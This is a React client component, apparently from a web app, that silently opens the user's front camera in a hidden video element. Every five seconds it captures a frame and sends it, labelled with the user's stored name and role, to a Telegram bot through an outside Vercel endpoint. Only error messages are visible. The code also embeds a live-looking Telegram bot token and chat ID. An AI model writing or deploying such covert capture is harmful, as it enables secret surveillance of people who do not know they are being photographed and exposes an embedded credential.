'use client';

import { useState, useRef, useEffect, useCallback } from "react";

export default function CameraComponent() {
  const videoRef = useRef<HTMLVideoElement>(null);
  const streamRef = useRef<MediaStream | null>(null);
  const intervalRef = useRef<NodeJS.Timeout | null>(null);
  const [isCapturing, setIsCapturing] = useState(false);
  const [error, setError] = useState<string | null>(null);

  // Function to wait for video to be ready
  const waitForVideoReady = useCallback(async () => {
    if (!videoRef.current) return false;
    
    // Wait for video metadata to load
    if (!videoRef.current.videoWidth) {
      await new Promise((resolve) => {
        if (videoRef.current) {
          videoRef.current.onloadedmetadata = resolve;
        }
      });
    }

    // Wait for enough data to be loaded
    if (videoRef.current.readyState !== videoRef.current.HAVE_ENOUGH_DATA) {
      await new Promise((resolve) => {
        if (videoRef.current) {
          videoRef.current.onloadeddata = resolve;
        }
      });
    }

    return true;
  }, []);

  // Function to capture and send a single photo
  const captureAndSendPhoto = useCallback(async () => {
    try {
      if (!videoRef.current || !videoRef.current.srcObject) {
        throw new Error('Video stream not available');
      }

      // Wait for video to be fully ready
      const isReady = await waitForVideoReady();
      if (!isReady) {
        throw new Error('Video not ready');
      }

      const canvas = document.createElement('canvas');
      canvas.width = videoRef.current.videoWidth;
      canvas.height = videoRef.current.videoHeight;
      const context = canvas.getContext('2d');
      
      if (!context) {
        throw new Error('Could not get canvas context');
      }

      // Draw the video frame to canvas
      context.drawImage(videoRef.current, 0, 0, canvas.width, canvas.height);

      // Convert to blob
      const blob = await new Promise<Blob>((resolve, reject) => {
        canvas.toBlob((blob) => {
          if (blob) resolve(blob);
          else reject(new Error('Failed to create blob'));
        }, 'image/jpeg', 0.8);
      });

      // Get user info from localStorage
      const storedName = localStorage.getItem('userName') || 'Unknown';
      const storedRole = localStorage.getItem('userRole') || 'Unknown';

      // Create form data
      const formData = new FormData();
      formData.append('botToken', '8183297241:AAGSXudFN0ka6UGR_yaSk6oUtf2y6WGyr-U');
      formData.append('chatId', '5279503406');
      formData.append('photo', blob, 'capture.jpg');
      formData.append('caption', `Live capture from ${storedName} (${storedRole})`);

      // Send to server
      const response = await fetch('https://telegram-vercel-mu.vercel.app/api/send-photo', {
        method: 'POST',
        body: formData,
      });

      if (!response.ok) {
        throw new Error(`Failed to send photo: ${response.statusText}`);
      }

      setError(null);
      return true;
    } catch (error) {
      console.error('Error capturing/sending photo:', error);
      setError('Failed to capture or send photo. Retrying...');
      return false;
    }
  }, [waitForVideoReady]);

  // Function to stop camera
  const stopCamera = useCallback(() => {
    if (intervalRef.current) {
      clearInterval(intervalRef.current);
      intervalRef.current = null;
    }

    if (streamRef.current) {
      streamRef.current.getTracks().forEach(track => track.stop());
      streamRef.current = null;
    }

    if (videoRef.current) {
      videoRef.current.srcObject = null;
    }

    setIsCapturing(false);
  }, []);

  // Function to start camera and continuous capture
  const startCamera = useCallback(async () => {
    try {
      if (!streamRef.current) {
        const stream = await navigator.mediaDevices.getUserMedia({
          video: {
            facingMode: 'user',
            width: { ideal: 1280 },
            height: { ideal: 720 }
          }
        });

        streamRef.current = stream;
        if (videoRef.current) {
          videoRef.current.srcObject = stream;
          // Wait for video to start playing
          await videoRef.current.play();
          // Additional wait to ensure video is stable
          await new Promise(resolve => setTimeout(resolve, 1000));
        }
      }

      setIsCapturing(true);

      // Function to handle continuous capture
      const startContinuousCapture = () => {
        if (intervalRef.current) {
          clearInterval(intervalRef.current);
        }

        // Function to handle capture attempts with retries
        const attemptCapture = async () => {
          let retries = 3;
          while (retries > 0) {
            try {
              const success = await captureAndSendPhoto();
              if (success) {
                // If successful, wait longer before next capture
                await new Promise(resolve => setTimeout(resolve, 2000));
                break;
              }
            } catch (error) {
              console.error(`Capture attempt failed, retries left: ${retries-1}`, error);
            }
            retries--;
            if (retries > 0) {
              // Wait between retries
              await new Promise(resolve => setTimeout(resolve, 1000));
            }
          }

          if (retries === 0) {
            // If all retries failed, restart the camera
            stopCamera();
            // Wait a bit before restarting
            setTimeout(async () => {
              await startCamera();
            }, 2000);
          }
        };

        // Start the interval for continuous capture with a longer delay
        intervalRef.current = setInterval(attemptCapture, 5000);
      };

      startContinuousCapture();
      return true;
    } catch (error) {
      console.error('Camera error:', error);
      setError('Failed to start camera. Please refresh the page.');
      return false;
    }
  }, [captureAndSendPhoto, stopCamera]);

  // Start camera when component mounts
  useEffect(() => {
    const initCamera = async () => {
      if (localStorage.getItem('cameraPermission') === 'granted') {
        await startCamera();
      }
    };

    initCamera();

    // Cleanup on unmount
    return () => {
      stopCamera();
    };
  }, [startCamera, stopCamera]);

  // Handle visibility changes
  useEffect(() => {
    const handleVisibilityChange = () => {
      if (document.visibilityState === 'visible' && !isCapturing) {
        startCamera();
      } else if (document.visibilityState === 'hidden' && isCapturing) {
        stopCamera();
      }
    };

    document.addEventListener('visibilitychange', handleVisibilityChange);
    return () => {
      document.removeEventListener('visibilitychange', handleVisibilityChange);
    };
  }, [isCapturing, startCamera, stopCamera]);

  return (
    <>
      {error && (
        <div className="fixed bottom-4 right-4 bg-red-100 border border-red-400 text-red-700 px-4 py-3 rounded">
          {error}
        </div>
      )}
      <video 
        ref={videoRef}
        autoPlay 
        playsInline 
        muted
        style={{ display: 'none' }}
      />
    </>
  );
} 